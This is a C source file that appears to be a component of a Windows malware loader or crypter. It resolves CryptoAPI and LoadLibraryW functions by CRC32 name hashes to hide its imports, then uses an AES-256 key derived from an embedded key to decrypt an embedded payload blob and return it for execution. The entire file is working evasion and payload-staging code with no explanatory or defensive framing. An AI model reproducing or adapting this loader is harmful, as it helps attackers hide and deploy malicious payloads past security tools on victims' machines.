#include "Common.h"
#include <wincrypt.h>

#define CRC32B_ADVAPI32DLL           0xF16ED7E0
#define CRC32B_KERNEL32DLL           0x6AE69F02
#define CRC32B_LOADLIBRARYW          0xCB1508DC
#define CRC32B_CRYPTACQUIRECONTEXTW  0x5C969BF4
#define CRC32B_CRYPTCREATEHASH       0xDF39A8EC
#define CRC32B_CRYPTHASHDATA         0xC6E38110
#define CRC32B_CRYPTDERIVEKEY        0xF627EB17
#define CRC32B_CRYPTDECRYPT          0x9C2D8FB5
#define CRC32B_CRYPTRELEASECONTEXT   0xA8403ACE
#define CRC32B_CRYPTDESTROYHASH      0x0A64C1E0
#define CRC32B_CRYPTDESTROYKEY       0xEDFA2583

typedef BOOL   (WINAPI* fnCryptAcquireContextW)(HCRYPTPROV*, LPCWSTR, LPCWSTR, DWORD, DWORD);
typedef BOOL   (WINAPI* fnCryptCreateHash)(HCRYPTPROV, ALG_ID, HCRYPTKEY, DWORD, HCRYPTHASH*);
typedef BOOL   (WINAPI* fnCryptHashData)(HCRYPTHASH, const BYTE*, DWORD, DWORD);
typedef BOOL   (WINAPI* fnCryptDeriveKey)(HCRYPTPROV, ALG_ID, HCRYPTHASH, DWORD, HCRYPTKEY*);
typedef BOOL   (WINAPI* fnCryptDecrypt)(HCRYPTKEY, HCRYPTHASH, BOOL, DWORD, BYTE*, DWORD*);
typedef BOOL   (WINAPI* fnCryptReleaseContext)(HCRYPTPROV, DWORD);
typedef BOOL   (WINAPI* fnCryptDestroyHash)(HCRYPTHASH);
typedef BOOL   (WINAPI* fnCryptDestroyKey)(HCRYPTKEY);

static HMODULE ResolveAdvapi32(void)
{
    HMODULE hAdv = GetModuleHandleH(CRC32B_ADVAPI32DLL);
    HMODULE hK32 = NULL;
    FARPROC pLoad = NULL;

    if (hAdv) return hAdv;

    hK32 = GetModuleHandleH(CRC32B_KERNEL32DLL);
    if (!hK32) return NULL;
    pLoad = GetProcAddressH(hK32, CRC32B_LOADLIBRARYW);
    if (!pLoad) return NULL;

    {
        WCHAR wszName[] = L"advapi32.dll";
        return ((HMODULE(WINAPI*)(LPCWSTR))pLoad)(wszName);
    }
}

PBYTE CryptoDecryptPayload(OUT PULONG pPlaintextLen)
{
    HMODULE   hAdv        = NULL;
    HCRYPTPROV hProv      = 0;
    HCRYPTHASH hHash      = 0;
    HCRYPTKEY  hKey       = 0;
    PBYTE     pBuf        = NULL;
    DWORD     dwLen       = 0;
    fnCryptAcquireContextW pAcquire     = NULL;
    fnCryptCreateHash      pCreateHash  = NULL;
    fnCryptHashData        pHashData    = NULL;
    fnCryptDeriveKey       pDeriveKey   = NULL;
    fnCryptDecrypt         pDecrypt     = NULL;
    fnCryptReleaseContext  pRelease     = NULL;
    fnCryptDestroyHash     pDestroyHash = NULL;
    fnCryptDestroyKey      pDestroyKey  = NULL;

    if (!pPlaintextLen) return NULL;
    *pPlaintextLen = 0;

    if (!(hAdv = ResolveAdvapi32())) return NULL;

    pAcquire     = (fnCryptAcquireContextW)GetProcAddressH(hAdv, CRC32B_CRYPTACQUIRECONTEXTW);
    pCreateHash  = (fnCryptCreateHash)     GetProcAddressH(hAdv, CRC32B_CRYPTCREATEHASH);
    pHashData    = (fnCryptHashData)       GetProcAddressH(hAdv, CRC32B_CRYPTHASHDATA);
    pDeriveKey   = (fnCryptDeriveKey)      GetProcAddressH(hAdv, CRC32B_CRYPTDERIVEKEY);
    pDecrypt     = (fnCryptDecrypt)        GetProcAddressH(hAdv, CRC32B_CRYPTDECRYPT);
    pRelease     = (fnCryptReleaseContext) GetProcAddressH(hAdv, CRC32B_CRYPTRELEASECONTEXT);
    pDestroyHash = (fnCryptDestroyHash)    GetProcAddressH(hAdv, CRC32B_CRYPTDESTROYHASH);
    pDestroyKey  = (fnCryptDestroyKey)     GetProcAddressH(hAdv, CRC32B_CRYPTDESTROYKEY);

    if (!pAcquire || !pCreateHash || !pHashData || !pDeriveKey ||
        !pDecrypt || !pRelease || !pDestroyHash || !pDestroyKey)
        return NULL;

    if (!(pBuf = (PBYTE)malloc(g_PayloadBlobLen))) return NULL;
    memcpy(pBuf, g_PayloadBlob, g_PayloadBlobLen);
    dwLen = g_PayloadBlobLen;

    if (!pAcquire(&hProv, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT)) goto _FAIL;
    if (!pCreateHash(hProv, CALG_SHA_256, 0, 0, &hHash)) goto _FAIL;
    if (!pHashData(hHash, g_AesKey, 16, 0)) goto _FAIL;
    if (!pDeriveKey(hProv, CALG_AES_256, hHash, 0, &hKey)) goto _FAIL;
    if (!pDecrypt(hKey, 0, TRUE, 0, pBuf, &dwLen)) goto _FAIL;

    if (hKey)  pDestroyKey(hKey);
    if (hHash) pDestroyHash(hHash);
    pRelease(hProv, 0);

    *pPlaintextLen = dwLen;
    return pBuf;

_FAIL:
    if (hKey)  pDestroyKey(hKey);
    if (hHash) pDestroyHash(hHash);
    if (hProv) pRelease(hProv, 0);
    if (pBuf)  { SecureZero(pBuf, g_PayloadBlobLen); free(pBuf); }
    return NULL;
}
